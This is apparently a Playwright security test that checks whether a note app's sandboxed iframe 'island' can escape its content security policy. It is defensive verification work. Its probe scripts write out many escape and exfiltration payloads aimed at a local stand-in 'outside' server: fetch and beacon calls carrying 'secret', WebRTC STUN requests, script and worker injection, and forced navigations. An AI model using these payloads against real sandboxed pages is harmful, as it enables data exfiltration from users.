// Can a custom view's island reach anything? The real island page
// (public/island.html) is framed as the editor frames it
// (src/viewIslands.ts: sandbox="allow-scripts", told `start` with the
// island's script), in a host page as each app has it:
//
//   browser  the host under /app's policy and the island under
//            /app/island's headers (cloud-worker/web/_headers)
//   mac      the host with the Mac window's meta policy (index.html) and
//            the island page with no headers, as the window's own files are
//
// The island's script then tries every way out it can, to a second server
// standing for the internet (and a UDP port standing for a STUN server),
// and to the note's page. Nothing may get through, the island must still
// run, and its markup must lose any frame. A control (no policy anywhere)
// shows the probes reach the outside when nothing stops them.
//
//   ENGINE=chromium|webkit HOSTS=browser,mac node verify-harness/drive-islands.mjs
//
// Starts its own servers (ports 1450, 1451 and UDP 3489): no vite needed.
// WebKit's run is the one that matters for the Mac and the iPhone.
import { chromium, webkit } from "playwright";
import { createServer } from "node:http";
import { createSocket } from "node:dgram";
import { existsSync, readFileSync } from "node:fs";
import { fileURLToPath } from "node:url";

const ENGINE = process.env.ENGINE ?? "chromium";
const HOSTS = (process.env.HOSTS ?? "browser,mac").split(",");
const HOME = 1450;
const OUT = 1451;
const STUN = 3489;
const OUTSIDE = `http://127.0.0.1:${OUT}`;
const repo = (rel) => fileURLToPath(new URL(`../${rel}`, import.meta.url));

// Each policy read from where the app has it, never retyped.
const headers = readFileSync(repo("cloud-worker/web/_headers"), "utf8");
const headerOf = (path) => headers.split(`\n${path}\n`)[1].match(/Content-Security-Policy: (.*)/)[1];
const APP_CSP = headerOf("/app");
const ISLAND_HEADER = headerOf("/app/island");
const MAC_META = readFileSync(repo("index.html"), "utf8").match(/<meta http-equiv="Content-Security-Policy" content="([^"]+)"/)[1];
const ISLAND = readFileSync(repo("public/island.html"), "utf8");
// The control's island: the same page with its own policy taken out.
const BARE_ISLAND = ISLAND.replace(/<meta\s+http-equiv="Content-Security-Policy"[^>]*\/>/, "");
if (BARE_ISLAND === ISLAND) throw new Error("public/island.html has no meta policy to take out");

let failed = 0;
function check(name, ok, detail = "") {
  console.log(`${ok ? "PASS" : "FAIL"}  ${name}${ok || !detail ? "" : `\n      ${detail}`}`);
  if (!ok) failed++;
}

// The editor's side, as viewIslands.ts has it: the frame, `start` on
// `ready`, then the block's data.
const HOST_JS = `
const params = new URLSearchParams(location.search);
window.__said = [];
const frame = document.createElement("iframe");
frame.setAttribute("sandbox", "allow-scripts");
frame.setAttribute("referrerpolicy", "no-referrer");
frame.src = params.get("island");
addEventListener("message", (event) => {
  if (event.source !== frame.contentWindow) return;
  const said = event.data;
  window.__said.push(said);
  if (said && said.doklin === "island" && said.type === "ready") {
    frame.contentWindow.postMessage({ doklin: "island", type: "start", style: "", markup: window.__markup, script: window.__attack }, "*");
    frame.contentWindow.postMessage({ doklin: "island", type: "data", data: { kind: "text", text: "secret words" }, theme: {}, scheme: "light" }, "*");
  }
});
Promise.all([fetch("/attack/" + params.get("attack")).then((r) => r.text()), fetch("/markup").then((r) => r.text())]).then(([attack, markup]) => {
  window.__attack = attack;
  window.__markup = markup;
  document.body.append(frame);
});
`;

// Markup that would load or frame something: the page takes it out.
const MARKUP = `<p id="kept">kept</p><iframe src="${OUTSIDE}/leak/markup-iframe"></iframe><object data="${OUTSIDE}/leak/markup-object"></object><embed src="${OUTSIDE}/leak/markup-embed"><link rel="stylesheet" href="${OUTSIDE}/leak/markup-link"><meta http-equiv="refresh" content="0;url=${OUTSIDE}/leak/markup-meta"><img src="${OUTSIDE}/leak/markup-img">`;

const PROBES = {
  // Ways out that leave the island where it is.
  quiet: `
    const said = (k, v) => parent.postMessage({ doklin: "island", type: "probe", k, v: String(v) }, "*");
    const tryIt = (k, f) => { try { const r = f(); said(k, r === undefined ? "ran" : r); } catch (e) { said(k, "threw " + e.name); } };
    doklin.ready(({ data }) => said("data", data.text));
    said("ran", "yes");
    said("markup", [document.getElementById("kept") ? "kept" : "lost", document.querySelectorAll("iframe, object, embed, link, meta[http-equiv=refresh]").length].join(" "));
    tryIt("parent.document", () => parent.document.title);
    tryIt("top.document", () => top.document.title);
    tryIt("localStorage", () => localStorage.length);
    tryIt("sessionStorage", () => sessionStorage.length);
    tryIt("document.cookie", () => { document.cookie = "a=b"; return document.cookie; });
    tryIt("indexedDB", () => indexedDB.open("x") && "opened");
    tryIt("origin", () => self.origin);
    tryIt("innerHTML", () => { document.body.innerHTML += "<b>x</b>"; return "set"; });
    tryIt("eval", () => eval("1 + 1"));
    tryIt("Function", () => new Function("return 2")());
    tryIt("doklin-replaced", () => { window.doklin = null; return window.doklin === null ? "replaced" : "kept"; });
    tryIt("trusted-types-policy", () => trustedTypes.createPolicy("doklin-island", { createScript: (s) => s }) && "made");
    tryIt("trusted-types-other", () => trustedTypes.createPolicy("other", { createScript: (s) => s }) && "made");
    tryIt("fetch", () => { fetch("${OUTSIDE}/leak/fetch?d=secret").then(() => said("fetch.done", "reached"), () => said("fetch.done", "failed")); });
    tryIt("fetch-no-cors", () => { fetch("${OUTSIDE}/leak/fetch-no-cors", { mode: "no-cors" }).then(() => said("fetch-no-cors.done", "reached"), () => said("fetch-no-cors.done", "failed")); });
    tryIt("xhr", () => { const x = new XMLHttpRequest(); x.open("GET", "${OUTSIDE}/leak/xhr"); x.send(); });
    tryIt("beacon", () => navigator.sendBeacon("${OUTSIDE}/leak/beacon", "secret"));
    tryIt("websocket", () => { new WebSocket("ws://127.0.0.1:${OUT}/leak/websocket"); });
    tryIt("eventsource", () => { new EventSource("${OUTSIDE}/leak/eventsource"); });
    tryIt("img", () => { const i = new Image(); i.src = "${OUTSIDE}/leak/img"; document.body.append(i); });
    tryIt("css-bg", () => { const d = document.createElement("div"); d.style.backgroundImage = "url(${OUTSIDE}/leak/css-bg)"; d.style.width = "10px"; d.style.height = "10px"; document.body.append(d); });
    tryIt("css-import", () => { const s = document.createElement("style"); s.textContent = "@import url(${OUTSIDE}/leak/css-import);"; document.head.append(s); });
    tryIt("font", () => { const f = new FontFace("x", "url(${OUTSIDE}/leak/font)"); f.load().catch(() => {}); });
    tryIt("link-stylesheet", () => { const l = document.createElement("link"); l.rel = "stylesheet"; l.href = "${OUTSIDE}/leak/link-stylesheet"; document.head.append(l); });
    tryIt("link-prefetch", () => { const l = document.createElement("link"); l.rel = "prefetch"; l.href = "${OUTSIDE}/leak/link-prefetch"; document.head.append(l); });
    tryIt("link-preload", () => { const l = document.createElement("link"); l.rel = "preload"; l.as = "image"; l.href = "${OUTSIDE}/leak/link-preload"; document.head.append(l); });
    tryIt("script-src", () => { const s = document.createElement("script"); s.src = "${OUTSIDE}/leak/script-src"; document.head.append(s); });
    tryIt("script-text", () => { const s = document.createElement("script"); s.textContent = "fetch('${OUTSIDE}/leak/script-text')"; document.head.append(s); });
    tryIt("iframe", () => { const f = document.createElement("iframe"); f.src = "${OUTSIDE}/leak/iframe"; document.body.append(f); });
    tryIt("object", () => { const o = document.createElement("object"); o.data = "${OUTSIDE}/leak/object"; document.body.append(o); });
    tryIt("audio", () => { const a = new Audio("${OUTSIDE}/leak/audio"); a.load(); });
    tryIt("video-poster", () => { const v = document.createElement("video"); v.poster = "${OUTSIDE}/leak/video-poster"; document.body.append(v); });
    tryIt("worker", () => { new Worker("${OUTSIDE}/leak/worker"); });
    tryIt("worker-blob", () => { new Worker(URL.createObjectURL(new Blob(["fetch('${OUTSIDE}/leak/worker-blob')"]))); });
    tryIt("svg-image", () => { const svg = document.createElementNS("http://www.w3.org/2000/svg", "svg"); const im = document.createElementNS("http://www.w3.org/2000/svg", "image"); im.setAttribute("href", "${OUTSIDE}/leak/svg-image"); svg.append(im); document.body.append(svg); });
    tryIt("about-blank-child", () => { const f = document.createElement("iframe"); document.body.append(f); f.contentWindow.fetch("${OUTSIDE}/leak/about-blank-child").catch(() => {}); return "made"; });
    tryIt("webrtc", () => {
      const pc = new RTCPeerConnection({ iceServers: [{ urls: "stun:127.0.0.1:${STUN}" }] });
      pc.createDataChannel("x");
      pc.createOffer().then((o) => pc.setLocalDescription(o));
      return "made";
    });
    tryIt("webrtc-child", () => {
      const f = document.createElement("iframe"); document.body.append(f);
      const P = f.contentWindow.RTCPeerConnection;
      const pc = new P({ iceServers: [{ urls: "stun:127.0.0.1:${STUN}" }] });
      pc.createDataChannel("x");
      pc.createOffer().then((o) => pc.setLocalDescription(o));
      return "made";
    });
    tryIt("webrtc-srcdoc-child", () => {
      const f = document.createElement("iframe");
      f.srcdoc = "<script>try{const pc=new RTCPeerConnection({iceServers:[{urls:'stun:127.0.0.1:${STUN}'}]});pc.createDataChannel('x');pc.createOffer().then(o=>pc.setLocalDescription(o))}catch(e){}<\\/script>";
      document.body.append(f);
      return "made";
    });
    tryIt("srcdoc-attr", () => { const f = document.createElement("iframe"); f.setAttribute("srcdoc", "<script>parent.postMessage({doklin:'island',type:'probe',k:'srcdoc-attr.ran',v:'yes'},'*')<\\/script>"); document.body.append(f); return "made"; });
    tryIt("javascript-url", () => { const f = document.createElement("iframe"); f.src = "javascript:parent.postMessage({doklin:'island',type:'probe',k:'javascript-url.ran',v:'yes'},'*')"; document.body.append(f); return "made"; });
    tryIt("popup", () => (window.open("${OUTSIDE}/leak/popup") ? "opened" : "refused"));
  `,
  // Ways out that take the island away: one each.
  "nav-self": `location.href = "${OUTSIDE}/leak/nav-self";`,
  "nav-link": `const a = document.createElement("a"); a.href = "${OUTSIDE}/leak/nav-link"; document.body.append(a); a.click();`,
  "nav-link-top": `const a = document.createElement("a"); a.href = "${OUTSIDE}/leak/nav-link-top"; a.target = "_top"; document.body.append(a); a.click();`,
  "nav-link-blank": `const a = document.createElement("a"); a.href = "${OUTSIDE}/leak/nav-link-blank"; a.target = "_blank"; document.body.append(a); a.click();`,
  "nav-meta": `const m = document.createElement("meta"); m.httpEquiv = "refresh"; m.content = "0;url=${OUTSIDE}/leak/nav-meta"; document.head.append(m);`,
  "nav-form": `const f = document.createElement("form"); f.action = "${OUTSIDE}/leak/nav-form"; f.method = "GET"; document.body.append(f); f.submit();`,
  "nav-top": `try { top.location = "${OUTSIDE}/leak/nav-top"; } catch (e) {}`,
  "nav-parent": `try { parent.location = "${OUTSIDE}/leak/nav-parent"; } catch (e) {}`,
  "nav-data": `location.href = "data:text/html,<script>fetch('${OUTSIDE}/leak/nav-data')<\\/script>";`,
  "nav-blob": `location.href = URL.createObjectURL(new Blob(["<script>fetch('${OUTSIDE}/leak/nav-blob')<\\/script>"], { type: "text/html" }));`,
};

const leaks = [];
const outside = createServer((req, res) => {
  leaks.push(req.url.split("?")[0].replace("/leak/", ""));
  res.writeHead(200, { "Access-Control-Allow-Origin": "*", "Content-Type": "text/html" });
  res.end("<p>outside</p>");
});
outside.on("upgrade", (req, socket) => {
  leaks.push(req.url.replace("/leak/", ""));
  socket.destroy();
});
await new Promise((r) => outside.listen(OUT, "127.0.0.1", r));
const stun = createSocket("udp4");
stun.on("message", () => leaks.push("webrtc (a STUN packet)"));
await new Promise((r) => stun.bind(STUN, "127.0.0.1", r));

// What each host serves: the note's page and the island's.
const HOST = {
  browser: { page: { "Content-Security-Policy": APP_CSP }, meta: "", island: ISLAND, islandHeaders: { "Content-Security-Policy": ISLAND_HEADER, "Referrer-Policy": "no-referrer" } },
  mac: { page: {}, meta: `<meta http-equiv="Content-Security-Policy" content="${MAC_META}" />`, island: ISLAND, islandHeaders: {} },
  control: { page: {}, meta: "", island: BARE_ISLAND, islandHeaders: {} },
  // The sealed page in a host with no policy: the host's is the guard.
  unguarded: { page: {}, meta: "", island: ISLAND, islandHeaders: {} },
};

const home = createServer((req, res) => {
  const url = new URL(req.url, `http://127.0.0.1:${HOME}`);
  const host = HOST[url.searchParams.get("host")];
  if (url.pathname === "/note" && host) {
    res.writeHead(200, { "Content-Type": "text/html; charset=utf-8", ...host.page });
    res.end(`<!doctype html><html><head><meta charset="utf-8">${host.meta}<title>Note</title></head><body><p>The note.</p><script src="/host.js"></script></body></html>`);
  } else if (url.pathname === "/host.js") {
    res.writeHead(200, { "Content-Type": "text/javascript" });
    res.end(HOST_JS);
  } else if (url.pathname === "/island" && host) {
    res.writeHead(200, { "Content-Type": "text/html; charset=utf-8", ...host.islandHeaders });
    res.end(host.island);
  } else if (url.pathname.startsWith("/attack/")) {
    res.writeHead(200, { "Content-Type": "text/plain" });
    res.end(PROBES[url.pathname.slice(8)] ?? "");
  } else if (url.pathname === "/markup") {
    res.writeHead(200, { "Content-Type": "text/plain" });
    res.end(MARKUP);
  } else {
    res.writeHead(404);
    res.end();
  }
});
await new Promise((r) => home.listen(HOME, "127.0.0.1", r));

const browser = await (ENGINE === "webkit" ? webkit : chromium).launch(
  ENGINE !== "webkit" && existsSync("/opt/pw-browsers/chromium") ? { executablePath: "/opt/pw-browsers/chromium", args: ["--no-sandbox"] } : {},
);
const context = await browser.newContext();
const popups = [];

async function run(host, attack) {
  const page = await context.newPage();
  page.on("popup", (p) => popups.push(p.url() || "a window"));
  await page.goto(`http://127.0.0.1:${HOME}/note?host=${host}&attack=${attack}&island=${encodeURIComponent(`/island?host=${host}`)}`);
  await page.waitForTimeout(2000);
  const said = await page.evaluate(() => window.__said);
  const topUrl = page.url();
  const islandUrl = page.frames()[1]?.url() ?? "";
  await page.close();
  return { said, topUrl, islandUrl };
}

const probe = (said) => Object.fromEntries(said.filter((s) => s && s.type === "probe").map((s) => [s.k, s.v]));

// The control: with no policy, the probes do reach the outside.
{
  const was = leaks.length;
  await run("control", "quiet");
  const got = leaks.slice(was);
  check("control: with no policy, an island's fetch reaches the outside (the probes are real)", got.includes("fetch"), got.join(", "));
  const nav = leaks.length;
  await run("control", "nav-self");
  check("control: with no policy, an island navigates itself to the outside", leaks.slice(nav).includes("nav-self"));
  // What keeps an island in is the page around it: a page with no policy
  // lets even the sealed page go.
  const guard = leaks.length;
  await run("unguarded", "nav-self");
  check("control: in a host with no frame-src, even the sealed island navigates itself out", leaks.slice(guard).includes("nav-self"));
}

for (const host of HOSTS) {
  const was = leaks.length;
  const popupsWere = popups.length;
  const quiet = await run(host, "quiet");
  const seen = probe(quiet.said);
  check(`${host}: the island runs, and is told its data`, seen.ran === "yes" && seen.data === "secret words", JSON.stringify(seen).slice(0, 300));
  check(`${host}: the page and the window around it are out of reach`, /threw/.test(seen["parent.document"]) && /threw/.test(seen["top.document"]), `${seen["parent.document"]} / ${seen["top.document"]}`);
  check(`${host}: no storage, no cookies, an origin that is nobody's`, /threw/.test(seen.localStorage) && /threw/.test(seen.sessionStorage) && seen["document.cookie"] !== "a=b" && seen.origin === "null", JSON.stringify([seen.localStorage, seen.sessionStorage, seen["document.cookie"], seen.indexedDB, seen.origin]));
  check(`${host}: no HTML or code made from text`, /threw/.test(seen.innerHTML) && /threw/.test(seen.eval) && /threw/.test(seen.Function) && /threw/.test(seen["trusted-types-policy"]) && /threw/.test(seen["trusted-types-other"]), JSON.stringify([seen.innerHTML, seen.eval, seen.Function, seen["trusted-types-policy"], seen["trusted-types-other"]]));
  check(`${host}: the island's API stays as the page made it`, seen["doklin-replaced"] !== "replaced", seen["doklin-replaced"]);
  check(`${host}: its markup keeps its words and loses every frame, object, link and refresh`, seen.markup === "kept 0", seen.markup);
  if (process.env.SAID) console.log(seen);
  check(`${host}: WebRTC is gone, in the island and in any frame it makes`, /threw/.test(seen.webrtc) && /threw/.test(seen["webrtc-child"]) && /threw/.test(seen["webrtc-srcdoc-child"]), JSON.stringify([seen.webrtc, seen["webrtc-child"], seen["webrtc-srcdoc-child"]]));
  check(`${host}: no script runs in a frame it makes`, !seen["srcdoc-attr.ran"] && !seen["javascript-url.ran"], JSON.stringify([seen["srcdoc-attr"], seen["javascript-url"]]));
  const quietLeaks = [...new Set(leaks.slice(was))];
  check(`${host}: nothing it tries reaches the outside`, quietLeaks.length === 0, quietLeaks.join(", "));
  check(`${host}: it opens no window`, popups.length === popupsWere && seen.popup !== "opened", `${seen.popup} ${popups.slice(popupsWere).join(", ")}`);
  for (const navigation of Object.keys(PROBES).filter((k) => k.startsWith("nav-"))) {
    const before = leaks.length;
    const opened = popups.length;
    const r = await run(host, navigation);
    const got = leaks.slice(before);
    check(
      `${host}: ${navigation} stays in`,
      got.length === 0 && r.topUrl.includes(`:${HOME}/note`) && popups.length === opened,
      `${got.join(", ")} ${r.topUrl} ${popups.slice(opened).join(", ")}`,
    );
  }
}

await browser.close();
outside.close();
home.close();
stun.close();
console.log(`\ndrive-islands (${ENGINE}): ${failed} failed`);
process.exit(failed ? 1 : 0);
